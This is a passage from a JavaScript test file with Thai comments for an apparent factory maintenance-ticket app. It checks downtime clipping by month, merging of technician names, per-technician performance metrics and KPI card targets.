  assert.ok(/function apiPmCleanOverlap\(token, commit\) \{\s*var user = requireAuth_\(token, 'LEAD'\)/.test(fs.readFileSync("gas/Code.gs", "utf8")), "ล้างงานซ้อนวันต้องหัวหน้าขึ้นไปเท่านั้น");
  assert.ok(idx.includes('id="pmTidyBtn"') && app.includes('addEventListener("click", tidyPmOverlap)'), "ต้องมีปุ่มล้างงานซ้อนวัน");
  assert.ok(app.indexOf('gsAuth("apiPmCleanOverlap", false)') < app.indexOf("confirm(tt(`พบงาน PM ที่ซ้อนวัน") && app.indexOf("confirm(tt(`พบงาน PM ที่ซ้อนวัน") < app.indexOf('gsAuth("apiPmCleanOverlap", true)'), "ต้องดูตัวอย่าง → ถามยืนยัน → ค่อยลบ");
}

/* ═══ ตัดเวลาเครื่องหยุดให้อยู่ในเดือน — ต้นเหตุที่ %Breakdown เคยเพี้ยน ═══
   ของจริงที่เจอบนหน้าจอ: ใบเดียวนับไป 46 วัน ในเดือนที่ให้เครื่องละ 24 วัน
   และสองใบแบบนั้นรวมกันเป็น 93% ของตัวเศษทั้งก้อน อีก 31 ใบแทบไม่มีผล */
{
  sandbox.setMachines([
    { name: "Cut Slot2",  group: "เครื่องจักรหลัก" },
    { name: "Die Cut",    group: "เครื่องจักรหลัก" },
    { name: "พัดลมออฟฟิศ", group: "เครื่องใช้ไฟฟ้า" },
  ]);
  const winOf = (year, month, all) =>
    periodWindow({ year, month, all, pm: { workHours: 576 } });

  /* ── ใบที่คร่อมสามเดือน ── */
  const span = mk("X1", "Cut Slot2", "2026-08-25T00:00:00Z",
                  { status: STATUS.DONE, completed_at: "2026-10-10T00:00:00Z" });
  const sp = stopSpan(span, "wait", Date.now());
  const full = (sp[1] - sp[0]) / 36e5;
  assert.ok(full > 1100, "ใบนี้ยาว ~46 วัน — ถ้าไม่ยาวเทสต์ที่เหลือก็ไม่ได้ทดสอบอะไร");

  const months = ["08", "09", "10", "11"].map((m) => {
    const w = winOf(2026, m, [span]);
    return overlapHours(sp[0], sp[1], w.from, w.to);
  });

  /* คุณสมบัติที่สำคัญที่สุด: หั่นแล้วเวลาต้องไม่หายและไม่งอก
     ถ้าผลรวมไม่เท่าความยาวจริง แปลว่าเดือนใดเดือนหนึ่งนับซ้ำหรือนับตก */
  const sum = months.reduce((a, b) => a + b, 0);
  assert.ok(Math.abs(sum - full) < 1e-6,
    `หั่นตามเดือนแล้วเวลาต้องเท่าเดิม: ${sum} ≠ ${full}`);

  // สิงหาคมต้องเหลือแค่ปลายเดือน ไม่ใช่ทั้ง 46 วันเหมือนสูตรเก่า
  const wAug = winOf(2026, "08", [span]);
  assert.strictEqual(months[0], (wAug.to - sp[0]) / 36e5, "สิงหาคม = ตั้งแต่วันแจ้งถึงสิ้นเดือน");
  assert.ok(months[0] < full / 4, "ถ้ายังได้เกือบทั้งใบ แปลว่ายังไม่ได้ตัด");
  assert.ok(months[1] > months[0], "กันยายนเต็มเดือนต้องมากกว่าเศษปลายสิงหาคม");
  assert.strictEqual(months[3], 0, "เดือนที่ใบปิดไปแล้วต้องเป็น 0 ไม่ใช่ค่าติดลบ");

  /* ── ใบที่แจ้งเดือนก่อนแล้วยังค้าง ต้องถูกนับเข้าเดือนนี้ ──
     สูตรเก่ากรองใบตามวันที่แจ้ง ใบพวกนี้จึงหายไปทั้งที่เครื่องยังหยุดอยู่จริง */
  const stuck = mk("X2", "Die Cut", "2026-07-10T00:00:00Z", { status: STATUS.REPAIR });
  const w9 = winOf(2026, "09", [stuck]);
  const r9 = breakdownSpan([stuck], w9, "wait");
  assert.strictEqual(r9.count, 1, "ใบที่แจ้งเดือนก่อนแต่ยังค้าง ต้องถูกนับเข้าเดือนนี้");
  assert.ok(r9.hours > 0);

  /* ── เพดานรายเครื่อง — สองใบของเครื่องเดียวกันที่เวลาซ้อนกัน ห้ามนับเวลาเดียวกันสองรอบ ── */
  const a = mk("X3", "Cut Slot2", "2026-09-01T00:00:00Z",
               { status: STATUS.DONE, completed_at: "2026-09-30T00:00:00Z" });
  const b = mk("X4", "Cut Slot2", "2026-09-02T00:00:00Z",
               { status: STATUS.DONE, completed_at: "2026-09-29T00:00:00Z" });
  const wSep = winOf(2026, "09", [a, b]);
  const capped = breakdownSpan([a, b], wSep, "wait");
  assert.strictEqual(capped.hours, 576, "เครื่องหนึ่งตัวหยุดได้มากสุดเท่าที่เดือนนั้นมีให้");
  assert.strictEqual(capped.capped, 1, "ต้องรายงานว่ามีการปัดลง ไม่ใช่ปัดเงียบ ๆ");

  assert.strictEqual(capped.merged, 1, "สองใบที่เวลาซ้อนกันต้องถูกรวมเป็นช่วงเดียว");

  /* ไม่มีเพดาน (ยังไม่กรอกชั่วโมงทำงาน) ต้องไม่ปัด และต้องไม่พังเพราะ Infinity
     ที่สำคัญกว่า: ต้องได้ "ช่วงรวม" (1–30 ก.ย. = 696 ชม.) ไม่ใช่ผลบวกของสองใบ (1,344 ชม.)
     ถ้าบวกตรง ๆ เครื่องที่ถูกแจ้งละเอียดจะดูเหมือนหยุดนานกว่าเครื่องที่แจ้งใบเดียว */
  const noCap = breakdownSpan([a, b], { ...wSep, cap: Infinity }, "wait");
  assert.strictEqual(noCap.capped, 0);
  assert.strictEqual(noCap.hours, 29 * 24, "ต้องเป็นช่วงรวม ไม่ใช่ผลบวกของทุกใบ");

  // ใบที่ไม่ทับกันบนเครื่องเดียวกันต้องบวกกันตามปกติ ไม่ใช่ถูกรวมทิ้ง
  const c1 = mk("X6", "Die Cut", "2026-09-01T00:00:00Z",
                { status: STATUS.DONE, completed_at: "2026-09-03T00:00:00Z" });
  const c2 = mk("X7", "Die Cut", "2026-09-10T00:00:00Z",
                { status: STATUS.DONE, completed_at: "2026-09-12T00:00:00Z" });
  const apart = breakdownSpan([c1, c2], { ...wSep, cap: Infinity }, "wait");
  assert.strictEqual(apart.hours, 96, "สองช่วงที่ไม่ทับกันต้องบวกกัน");
  assert.strictEqual(apart.merged, 0);

  /* ── งานที่ไม่ใช่เครื่องจักรผลิตยังต้องถูกตัดออกเหมือนเดิม ── */
  const fan = mk("X5", "พัดลมออฟฟิศ", "2026-09-05T00:00:00Z",
                 { status: STATUS.DONE, completed_at: "2026-09-06T00:00:00Z" });
  assert.strictEqual(breakdownSpan([fan], wSep, "wait").count, 0, "พัดลมออฟฟิศไม่ใช่สายการผลิตหยุด");

  /* ── kpiSummary: ส่งหน้าต่างเข้าไปแล้วต้องได้เลขที่ต่ำลงจริง ไม่ใช่เท่าเดิม ── */
  const aug = [span];
  sandbox.setTickets(aug);
  const kOld = kpiSummary(aug, 72, { workHours: 576 }, 30);            // ทางเดิม ไม่ตัดเดือน
  const kNew = kpiSummary(aug, 72, { workHours: 576 }, 30, wAug);      // ตัดตามเดือน
  assert.ok(kOld.machineDowntime > kNew.machineDowntime,
    "ตัดตามเดือนแล้วตัวเศษต้องเล็กลง ไม่งั้นแปลว่าไม่ได้ตัด");
  assert.strictEqual(kNew.breakdownClipped, true);
  assert.strictEqual(kOld.breakdownClipped, false, "ทางเดิมต้องยังใช้ได้ สำหรับที่เรียกแบบไม่มีเดือน");
  /* ใบนี้เป็นของเครื่องตัวเดียว ซึ่งเดือนหนึ่งหยุดได้มากสุด 576 ชม.
     สูตรเก่าให้ค่าเกินนั้น = นับเวลาของเดือนอื่นมาใส่เดือนนี้จริง ไม่ใช่เทสต์เดาเอา */
  assert.ok(kOld.machineDowntime > 576,
    "ยืนยันว่าสูตรเก่าให้เครื่องเดียวหยุดเกินชั่วโมงที่เดือนนั้นมีให้");
  assert.ok(kNew.machineDowntime <= 576, "ค่าใหม่ต้องไม่เกินโควตาของเครื่องในเดือนนั้น");
}

/* ═══ ช่างลงมือ: ช่อง "ใช้เวลา" ที่ช่างกรอกต้องถูกนับ ไม่ใช่เฉพาะปุ่มเริ่มซ่อม ═══
   เคยพลาดมาแล้วจริง — ตอนเปลี่ยนมาตัดเวลาตามเดือน โค้ดอ่านแต่ started_at
   ค่าต่ำจึงกลายเป็น 0 น. ทั้งตาราง ทั้งที่ช่างกรอกนาทีไว้ครบ */
{
  sandbox.setMachines([{ name: "Cut Slot2", group: "เครื่องจักรหลัก" },
                       { name: "Mixer 2",   group: "เครื่องจักรรอง" }]);
  const now = Date.now();
  const winSep = periodWindow({ year: 2026, month: "09", all: [], pm: {}, group: "" });

  // กรอกช่อง "ใช้เวลา" อย่างเดียว ไม่ได้กดปุ่มเริ่มซ่อม — เคสที่พบมากที่สุดของจริง
  const byMinutes = mk("W1", "Cut Slot2", "2026-09-05T00:00:00Z",
    { status: STATUS.DONE, completed_at: "2026-09-08T00:00:00Z", repair_minutes: 90 });
  const sp = stopSpan(byMinutes, "wrench", now);
  assert.ok(sp, "ใบที่กรอกนาทีไว้ต้องมีช่วงเวลาช่างลงมือ ไม่ใช่ null");
  assert.strictEqual((sp[1] - sp[0]) / 36e5, 1.5, "90 นาที = 1.5 ชม.");
  assert.strictEqual(sp[1], Date.parse(byMinutes.completed_at), "ยึดท้ายไว้ที่เวลาปิดใบ");
  assert.strictEqual(breakdownSpan([byMinutes], winSep, "wrench").hours, 1.5);

  // กดปุ่มอย่างเดียว ไม่ได้กรอกนาที
  const byButton = mk("W2", "Cut Slot2", "2026-09-05T00:00:00Z",
    { status: STATUS.DONE, started_at: "2026-09-07T00:00:00Z", completed_at: "2026-09-08T00:00:00Z" });
  assert.strictEqual((stopSpan(byButton, "wrench", now).reduce((a, b) => b - a)) / 36e5, 24);

  // มีทั้งคู่ → เชื่อเลขที่คนกรอก เหมือนที่ wrenchHours ทำ จะได้ไม่ขัดกันเองสองหน้าจอ
  const both = { ...byButton, ticket_id: "W3", repair_minutes: 30 };
  const bs = stopSpan(both, "wrench", now);
  assert.strictEqual((bs[1] - bs[0]) / 36e5, 0.5);
  assert.strictEqual(wrenchHours(both), 0.5, "ต้องตรงกับ wrenchHours ที่หน้าอื่นใช้");

  // ไม่มีทั้งสองอย่าง = ไม่รู้ ต้องคืน null ไม่ใช่ 0
  const neither = mk("W4", "Cut Slot2", "2026-09-05T00:00:00Z",
    { status: STATUS.DONE, completed_at: "2026-09-08T00:00:00Z" });
  assert.strictEqual(stopSpan(neither, "wrench", now), null);
  assert.strictEqual(breakdownSpan([neither], winSep, "wrench").count, 0);

  /* ═══ ฟิลเตอร์กลุ่มเครื่องจักร — ตัวเศษและตัวหารต้องขยับพร้อมกัน ═══ */
  const main = mk("G1", "Cut Slot2", "2026-09-01T00:00:00Z",
    { status: STATUS.DONE, completed_at: "2026-09-03T00:00:00Z" });
  const sub = mk("G2", "Mixer 2", "2026-09-01T00:00:00Z",
    { status: STATUS.DONE, completed_at: "2026-09-02T00:00:00Z" });
  const both2 = [main, sub];
  const w = (g) => periodWindow({ year: 2026, month: "09", all: both2, pm: { workHours: 576 }, group: g });

  assert.strictEqual(breakdownSpan(both2, w(""), "wait").hours, 72, "ทั้งหมด = 48 + 24");
  assert.strictEqual(breakdownSpan(both2, w("เครื่องจักรหลัก"), "wait").hours, 48);
  assert.strictEqual(breakdownSpan(both2, w("เครื่องจักรรอง"), "wait").hours, 24);

  sandbox.setTickets(both2);
  const kAll  = kpiSummary(both2, 72, { workHours: 576 }, 30, w(""));
  const kMain = kpiSummary(both2, 72, { workHours: 576 }, 30, w("เครื่องจักรหลัก"));
  assert.strictEqual(kAll.fleet, 2, "ทั้งหมด = เครื่องหลัก + เครื่องรอง");
  assert.strictEqual(kMain.fleet, 1, "ตัวหารต้องนับเฉพาะเครื่องในกลุ่มที่เลือก");
  assert.strictEqual(kMain.bdGroup, "เครื่องจักรหลัก");
  /* ถ้าลืมขยับตัวหาร เลขของกลุ่มเดียวจะเล็กลงครึ่งหนึ่งแบบเงียบ ๆ
     เทสต์นี้จึงเช็คค่าจริง ไม่ใช่แค่เช็คว่าตัวเศษเปลี่ยน */
  assert.strictEqual(kMain.breakdownRate, Math.round(48 / 576 * 1000) / 10);
  assert.strictEqual(kAll.breakdownRate, Math.round(72 / 1152 * 1000) / 10);
}

/* ═══ เป้าหมายบนการ์ด KPI ต้องตรงกับไฟล์ KPI Report ของแผนก ═══
   เป้าพวกนี้อยู่ใน panelKpi ซึ่งต้องมี DOM ถึงจะรันได้ จึงตรวจที่ตัวหนังสือในไฟล์แทน
   เป็นการตรวจที่อ่อน แต่จับสิ่งที่พังบ่อยที่สุดได้: มีคนแก้เกณฑ์สีโดยไม่แก้ป้ายเป้า
   แล้วหน้าจอขึ้นเขียวทั้งที่เอกสารบอกว่าตก ซึ่งไม่มีใครจับได้จนถึงวันตรวจ

   ที่มาของตัวเลข: เซลล์ D7 แถว "เป้าหมาย" หัวชีตทั้งสี่ของ KPI Report <เดือน>69.xlsx */
{
  const src = fs.readFileSync("gas/app.html", "utf8");

  // ป้ายเป้าที่แสดงบนการ์ด
  for (const txt of ["%การซ่อมเครื่องจักรซ้ำ ≤ 10%", "ใบแจ้งซ่อมคงค้างเป็น 0",
                     "ทำตามแผนซ่อมบำรุง (PM) 100%", "ไม่เกิน 3% ต่อเดือน"]) {
    assert.ok(src.includes(txt), `หายไปจากการ์ด KPI: ${txt}`);
  }

  // เกณฑ์สีต้องเป็นเลขเดียวกับป้าย ไม่ใช่เลขที่เราคิดเอง
  assert.ok(src.includes("color: ok(k.repeatRate <= 10)"), "% ซ่อมซ้ำ ต้องเขียวที่ <= 10 ตามเอกสาร");
  assert.ok(src.includes("ok((k.breakdownRate ?? 0) <= 3)"), "% Breakdown ต้องเขียวที่ <= 3 ตามเอกสาร");
  assert.ok(src.includes("color: ok(k.pmRate === 100)"), "% PM ต้องเขียวที่ = 100 เป๊ะ");
  assert.ok(src.includes("color: ok(!k.open)"), "ใบคงค้าง ต้องเขียวเมื่อเป็น 0 เท่านั้น");

  // สี่ใบนี้ต้องติดดาว และต้องไม่มีใบอื่นติดไปด้วย
  assert.strictEqual((src.match(/star: true/g) || []).length, 4,
    "KPI ที่ไฟล์ของแผนกใช้ประเมินมี 4 ตัว — ติดดาวเกินหรือขาดแปลว่าจัดกลุ่มผิด");

  // ป้ายตัดสินต้องใช้คำเดียวกับช่อง Judgement ในไฟล์ จะได้ลอกลงเอกสารได้ตรงคำ
  assert.ok(src.includes('"บรรลุเป้าหมาย" : "ไม่บรรลุเป้าหมาย"'), "ป้ายต้องใช้คำเดียวกับไฟล์");

  // กลุ่มการ์ดต้องมีสองกลุ่มจริง ไม่ใช่กองเดียวเหมือนเดิม
  assert.ok(src.includes("const kpiSection = ("), "ต้องมีตัวช่วยวาดหัวข้อกลุ่ม");
  assert.strictEqual((src.match(/\n    kpiSection\(/g) || []).length, 2,
    "การ์ด KPI ต้องแบ่งเป็น 2 กลุ่ม — ตัวที่ถูกประเมิน กับตัวที่เอาไว้วิเคราะห์");
}

/* ═══ Phase 0: ล็อกชื่อช่าง — ชื่อเดียวกันต้องไม่กระจายเป็นหลายคนในสถิติรายคน ═══
   ปัญหาเดียวกับชื่อเครื่องจักรที่เคยแตก 117 แบบ แก้ด้วยกลไกเดียวกัน (ตารางชื่อเดิม) */
{
  const gas = {};
  vm.runInNewContext(fs.readFileSync("gas/Code.gs", "utf8"), gas);
  gas.readSheet_ = () => [
    { 'ชื่อ-นามสกุล': 'ช่างชล',  'บทบาท': 'TECH', 'ใช้งาน': 'ใช่', 'ชื่อเดิมที่เคยใช้': 'ชล, นายชล' },
    { 'ชื่อ-นามสกุล': 'ช่างตั้ม', 'บทบาท': 'TECH', 'ใช้งาน': 'ใช่', 'ชื่อเดิมที่เคยใช้': 'ตั้ม' },
    { 'ชื่อ-นามสกุล': 'ลาออกไปแล้ว', 'บทบาท': 'TECH', 'ใช้งาน': 'ไม่', 'ชื่อเดิมที่เคยใช้': '' },
  ];
  const { canonTech_ } = gas;

  assert.strictEqual(canonTech_('ชล'), 'ช่างชล', 'ชื่อเล่นต้องถูกแปลงเป็นชื่อมาตรฐาน');
  assert.strictEqual(canonTech_('นายชล'), 'ช่างชล');
  assert.strictEqual(canonTech_('ช่างชล'), 'ช่างชล', 'ชื่อที่ถูกอยู่แล้วต้องไม่ถูกแปลงเพี้ยน');
  assert.strictEqual(canonTech_('  ชล  '), 'ช่างชล', 'ช่องว่างหัวท้ายต้องไม่ทำให้แมตช์พลาด');

  // ใบเดียวมีช่างหลายคน — ต้องแปลงทีละชื่อ ไม่ใช่ทั้งก้อน
  assert.strictEqual(canonTech_('ชล, ตั้ม'), 'ช่างชล, ช่างตั้ม');

  /* คนเดียวกันถูกพิมพ์สองแบบในใบเดียว ต้องเหลือชื่อเดียว
     ถ้าไม่ตัดซ้ำ ช่างคนนั้นจะได้เครดิตสองเท่าจากใบเดียว ซึ่งเป็นสิ่งที่ Phase 0 ต้องกัน */
  assert.strictEqual(canonTech_('ชล, ช่างชล'), 'ช่างชล');

  // ชื่อที่ไม่รู้จักต้องปล่อยผ่าน ไม่ใช่ throw หรือทิ้ง — ใบเก่ามี "Supplier" และคนที่ลาออกไปแล้ว
  assert.strictEqual(canonTech_('Supplier'), 'Supplier');
  assert.strictEqual(canonTech_('ชล, 2K'), 'ช่างชล, 2K');

  // คนที่ปิด "ใช้งาน" ไม่อยู่ในทีมแล้ว ชื่อจึงไม่ถูกแปลง แต่ต้องยังบันทึกได้
  assert.strictEqual(canonTech_('ลาออกไปแล้ว'), 'ลาออกไปแล้ว');

  assert.strictEqual(canonTech_(''), '');
  assert.strictEqual(canonTech_(null), '');

  // คอลัมน์ alias ต้องต่อท้าย ไม่สลับ 9 ช่องแรกที่ Auth.gs ของโปรเจค Stock ใช้อยู่
  /* ต้องแปลงที่ updateTicketInternal_ ซึ่งเป็นทางเข้าเดียวของทุกการเขียนชีต
     (แก้ใบ · จ่ายงานหลายใบ · ตรวจรับ) ถ้าไปดักที่ apiUpdateTicket จะหลุดทางอื่น */
  const src = fs.readFileSync("gas/Code.gs", "utf8");
  const fn = src.slice(src.indexOf("function updateTicketInternal_"));
  assert.ok(fn.slice(0, 600).includes("canonTech_(changes[f])"),
    "ต้องแปลงชื่อที่ updateTicketInternal_ ไม่งั้นทางเขียนอื่นยังเขียนชื่อดิบลงชีตได้");

  assert.strictEqual(gas.USERS_HEAD[9], 'ชื่อเดิมที่เคยใช้');
  assert.strictEqual(gas.USERS_HEAD.slice(0, 9).join(','),
    'อีเมล,ชื่อ-นามสกุล,บทบาท,ใช้งาน,PIN,SALT,FAILED,LOCKED,รูป',
    'สลับลำดับ 9 คอลัมน์แรกแล้วระบบล็อกอินของโปรเจค Stock จะอ่านผิดช่อง');
}

/* หน้าเว็บต้องไม่มีช่องพิมพ์ชื่อช่างอิสระหลงเหลือ ไม่งั้นข้อมูลแตกกลับมาอีก */
{
  const app = fs.readFileSync("gas/app.html", "utf8");
  assert.ok(!/id="mTech"[^>]*class="inp"/.test(app), 'ช่อง "ผู้เข้าซ่อม" ต้องเป็นชิป ไม่ใช่ input');
  assert.ok(app.includes('nameChips(t.technician, "tech")'), "ต้องวาดชิปจากรายชื่อทีม");
  assert.ok(app.includes('#mAssign .chip, #mTech .chip'),
    "ชิปผู้เข้าซ่อมต้องกดสลับได้ ไม่งั้นเลือกไม่ได้เลย");
}

/* ═══ Phase 1: ผลงานช่างรายคน ═══
   ตัวเลขรายคนจะถูกเอาไปตัดสินคน จึงต้องผิดยากกว่าตัวเลขของเครื่องจักร
   ทุกเคสที่นี่มาจากข้อผิดพลาดที่เคยคิดจะปล่อยผ่าน ไม่ใช่เคสสมมติให้ครบ ๆ */
{
  sandbox.setMachines([{ name: "Cut Slot2", group: "เครื่องจักรหลัก" },
                       { name: "Die Cut",   group: "เครื่องจักรหลัก" }]);
  const t = (id, opt = {}) => ({
    ticket_id: id, machine_name: "Cut Slot2", description: "อาการ " + id,
    created_at: "2026-09-01T00:00:00Z", completed_at: "2026-09-01T04:00:00Z",
    status: STATUS.DONE, cost: 0, reject_count: 0, repair_minutes: 60,
    started_at: "", repair_action: "เปลี่ยนอะไหล่", technician: "ชล",
    assignee: "", vendor: "", pr_no: "", verification_status: "", ...opt,
  });

  /* ── เครดิตงาน ── */
  {
    // ผู้เข้าซ่อมมาก่อนผู้รับผิดชอบ — คนที่ลงมือจริงคือคนที่ควรได้เครดิต
    const r = techScore([t("A", { technician: "ชล", assignee: "ตั้ม" })], { open: [], pmItems: [] });
    assert.strictEqual(r.length, 1);
    assert.strictEqual(r[0].name, "ชล", "มีผู้เข้าซ่อมแล้วต้องไม่ให้เครดิตผู้รับผิดชอบ");

    // ไม่ได้กรอกผู้เข้าซ่อม ค่อยตกมาที่ผู้รับผิดชอบ ไม่ใช่หายไปเฉย ๆ
    const r2 = techScore([t("B", { technician: "", assignee: "ตั้ม" })], { open: [], pmItems: [] });
    assert.strictEqual(r2[0].name, "ตั้ม");

    // ใบเดียวช่วยกันหลายคน ทุกคนได้เครดิตเต็มใบ
    const r3 = techScore([t("C", { technician: "ชล, ตั้ม" })], { open: [], pmItems: [] });
    assert.strictEqual(r3.length, 2);
    assert.ok(r3.every((x) => x.closed === 1));

    // ใบที่ยังไม่ปิดต้องไม่ถูกนับเป็นผลงาน
    assert.strictEqual(
      techScore([t("D", { status: STATUS.REPAIR, completed_at: "" })], { open: [], pmItems: [] }).length,
      0, "ใบที่ยังไม่ปิดไม่ใช่ผลงาน");
  }

  /* ── First-Time Fix: ตัวหารคือ "ใบที่ถูกตรวจรับ" ไม่ใช่ใบทั้งหมด ── */
  {
    const r = techScore([
      t("E1", { verification_status: "ผ่าน", reject_count: 0 }),
      t("E2", { verification_status: "ผ่าน", reject_count: 2 }),
      t("E3", { verification_status: "" }),              // ยังไม่ตรวจรับ = ไม่รู้ผล
    ], { open: [], pmItems: [] })[0];
    assert.strictEqual(r.verified, 2, "ใบที่ไม่ถูกตรวจรับต้องไม่อยู่ในตัวหาร");
    assert.strictEqual(r.ftfRate, 50);

    // ไม่มีใบไหนถูกตรวจรับเลย = ไม่รู้ผล ต้องคืน null ไม่ใช่ 100%
    assert.strictEqual(techScore([t("E4")], { open: [], pmItems: [] })[0].ftfRate, null,
      "ไม่มีข้อมูลต้องเป็น null ไม่ใช่เลขสวยที่หลอกคนอ่าน");
  }

  /* ── ตรงเวลา: ใบที่รอของจากข้างนอก ช่างเร่งเองไม่ได้ ต้องไม่เอามาตัดสิน ── */
  {
    const late = { created_at: "2026-09-01T00:00:00Z", completed_at: "2026-09-20T00:00:00Z",
                   due_at: "2026-09-02T00:00:00Z" };
    const r = techScore([
      t("F1", late),                                  // ช้าเพราะช่าง
      t("F2", { ...late, vendor: "ร้านกลึง" }),        // ช้าเพราะส่งออกไปข้างนอก
      t("F3", { ...late, pr_no: "PR2569-001" }),      // ช้าเพราะรอจัดซื้อ
    ], { open: [], pmItems: [] })[0];
    assert.strictEqual(r.onTimeBase, 1, "ใบที่รอของนอกต้องถูกตัดออกจากตัวหาร");
    assert.strictEqual(r.onTimeRate, 0);
    assert.strictEqual(waitedOutside({ vendor: " " }), false, "ช่องว่างล้วนไม่ใช่การส่งออกจริง");
  }

  /* ── วินัยการบันทึก: ต้องมีทั้งเวลาซ่อมและสิ่งที่ทำ ขาดอย่างใดอย่างหนึ่งไม่ผ่าน ── */
  {
    assert.strictEqual(loggedWell({ repair_minutes: 60, repair_action: "x" }), true);
    assert.strictEqual(loggedWell({ started_at: "2026-09-01T00:00:00Z", repair_action: "x" }), true,
      "กดปุ่มเริ่มซ่อมก็นับ ไม่ใช่บังคับกรอกนาทีอย่างเดียว");
    assert.strictEqual(loggedWell({ repair_minutes: 60, repair_action: "  " }), false,
      "เว้นว่างด้วยช่องว่างต้องไม่ผ่าน");
    assert.strictEqual(loggedWell({ repair_minutes: 0, repair_action: "x" }), false);

    const r = techScore([t("G1"), t("G2", { repair_action: "", repair_minutes: 0 })],
                        { open: [], pmItems: [] })[0];
    assert.strictEqual(r.logRate, 50);
  }

  /* ── ซ่อมซ้ำ: ความรับผิดอยู่ที่คนที่ปิดใบก่อนหน้า ไม่ใช่คนที่มารับใบใหม่ ──
     ถ้าโทษคนรับใบใหม่ ช่างจะเลี่ยงไม่รับงานต่อจากเพื่อน ซึ่งทำให้ทีมพัง */
  {
    const r = techScore([
      t("H1", { technician: "ชล", created_at: "2026-09-01T00:00:00Z" }),
      t("H2", { technician: "ตั้ม", created_at: "2026-09-10T00:00:00Z" }),   // เครื่องเดิมกลับมาใน 9 วัน
    ], { open: [], pmItems: [], repeatWin: 30 });
    const chol = r.find((x) => x.name === "ชล"), tum = r.find((x) => x.name === "ตั้ม");
    assert.strictEqual(chol.repeats, 1, "คนที่ซ่อมรอบแรกเป็นคนรับผิด");
    assert.strictEqual(tum.repeats, 0, "คนที่มารับใบใหม่ไม่ใช่คนผิด");
    assert.strictEqual(chol.repeatRate, 100);

    /* ใบก่อนหน้าที่ยังไม่ปิด ยังไม่ถือว่า "ซ่อมแล้วกลับมาเสีย"
       ถ้าไม่กัน repeats จะมากกว่า closed แล้ว % ซ่อมซ้ำของคนนั้นทะลุ 100% */
    const stillOpen = techScore([
      t("H5", { technician: "ชล", status: STATUS.REPAIR, completed_at: "",
                created_at: "2026-09-01T00:00:00Z" }),
      t("H6", { technician: "ตั้ม", created_at: "2026-09-05T00:00:00Z" }),
    ], { open: [], pmItems: [], repeatWin: 30 });
    assert.strictEqual(stillOpen.find((x) => x.name === "ชล"), undefined,
      "ใบที่ยังไม่ปิดต้องไม่ทำให้คนนั้นโผล่มาพร้อมยอดซ่อมซ้ำ");

    // นอกกรอบวันต้องไม่นับ
    const far = techScore([
      t("H3", { technician: "ชล", created_at: "2026-09-01T00:00:00Z" }),
      t("H4", { technician: "ตั้ม", created_at: "2026-11-01T00:00:00Z" }),
    ], { open: [], pmItems: [], repeatWin: 30 }).find((x) => x.name === "ชล");
    assert.strictEqual(far.repeats, 0);
  }

  /* ── PM ตามแผน ── */
  {
    const r = techScore([t("I1")], { open: [], pmItems: [
      { owner: "ชล", actual: "2026-09-02" },
      { owner: "ชล", actual: "" },
      { owner: "ตั้ม", actual: "2026-09-03" },
    ] });
    const chol = r.find((x) => x.name === "ชล");
    assert.strictEqual(chol.pmPlan, 2);
    assert.strictEqual(chol.pmRate, 50);

    // ยังไม่ได้เปิดหน้าแผน PM = ไม่มีข้อมูล ต้องเป็น null ไม่ใช่ 0%
    assert.strictEqual(techScore([t("I2")], { open: [], pmItems: [] })[0].pmRate, null);

    // คนที่มีแต่งาน PM ยังไม่เคยปิดใบซ่อม ต้องยังโผล่ในรายงาน ไม่ใช่หายไป
    const only = techScore([], { open: [], pmItems: [{ owner: "โฟร์", actual: "" }] });
    assert.strictEqual(only.length, 1);
    assert.strictEqual(only[0].closed, 0);
  }

  /* ── ข้อมูลน้อยต้องบอกว่าน้อย ไม่ใช่โชว์เลขที่ดูเหมือนตัดสินได้ ── */
  {
    const few = techScore([t("J1"), t("J2")], { open: [], pmItems: [] })[0];
    assert.strictEqual(few.enough, false, `ปิด 2 ใบยังไม่พอตัดสิน (เกณฑ์ ${TECH_MIN_N})`);
    const many = techScore(["K1", "K2", "K3", "K4", "K5"].map((id) => t(id)),
                           { open: [], pmItems: [] })[0];
    assert.strictEqual(many.enough, true);
  }

  /* ── งานค้าง: ไม่ขึ้นกับช่วงเวลาที่เลือก เพราะคำถามคือ "ตอนนี้ใครงานล้น" ── */
  {
    const r = techScore([t("L1", { repair_minutes: 90 })], {
      pmItems: [],
      open: [{ assignee: "ชล" }, { assignee: "ชล" }, { assignee: "ตั้ม" }],
      weekHours: 45,
    });
    const chol = r.find((x) => x.name === "ชล");
    assert.strictEqual(chol.open, 2);
    // 2 ใบ × มัธยฐาน 1.5 ชม. ÷ 45 ชม./สัปดาห์
    assert.strictEqual(chol.backlogWeeks, Math.round((2 * 1.5 / 45) * 10) / 10);

    // ไม่เคยปิดใบ = ไม่รู้ว่าใบหนึ่งใช้เวลาเท่าไหร่ ต้องไม่เดาเป็น 0
    assert.strictEqual(r.find((x) => x.name === "ตั้ม").backlogWeeks, null);
  }
}

/* ═══ Phase 2: กดตัวเลขของช่างแล้วต้องเห็นใบที่ประกอบเป็นเลขนั้น ═══
   ตัวเลขรายคนจะถูกเอาไปคุยกับเจ้าตัว ถ้ากดดูที่มาไม่ได้ก็เถียงกันไม่จบ */
{
  sandbox.setMachines([{ name: "Cut Slot2", group: "เครื่องจักรหลัก" }]);
  const t = (id, opt = {}) => ({
    ticket_id: id, machine_name: "Cut Slot2", description: "อาการ " + id,
    created_at: "2026-09-01T00:00:00Z", completed_at: "2026-09-01T04:00:00Z",
    status: STATUS.DONE, cost: 0, reject_count: 0, repair_minutes: 60,
    started_at: "", repair_action: "เปลี่ยนอะไหล่", technician: "ชล",
    assignee: "", vendor: "", pr_no: "", verification_status: "", ...opt,
  });

  const list = [
    t("P1"),
    t("P2", { verification_status: "ผ่าน", reject_count: 1 }),
    t("P3", { technician: "ตั้ม" }),                       // คนอื่น ต้องไม่หลุดเข้ามา
    t("P4", { technician: "ชล", created_at: "2026-09-12T00:00:00Z" }),  // ซ้ำกับ P1..P3
  ];
  sandbox.setTickets([...list, { ticket_id: "P9", status: STATUS.REPAIR, assignee: "ชล",
    machine_name: "Cut Slot2", created_at: "2026-09-20T00:00:00Z", completed_at: "" }]);
  const p = { list, pm: {}, year: 2026, month: "09" };

  // ทางแยกต้องวิ่งเข้า techDrill ไม่ใช่ตกลง switch ของ KPI แผนก
  const viaKey = kpiDrill("tech:closed", {}, p, 72, "ชล");
  assert.ok(viaKey, 'kpiDrill ต้องรับ key "tech:*" ได้ ไม่งั้นกดตัวเลขแล้วไม่มีอะไรเกิดขึ้น');
  assert.ok(viaKey.title.includes("ชล"), "หัวตารางต้องบอกว่าเป็นของใคร");

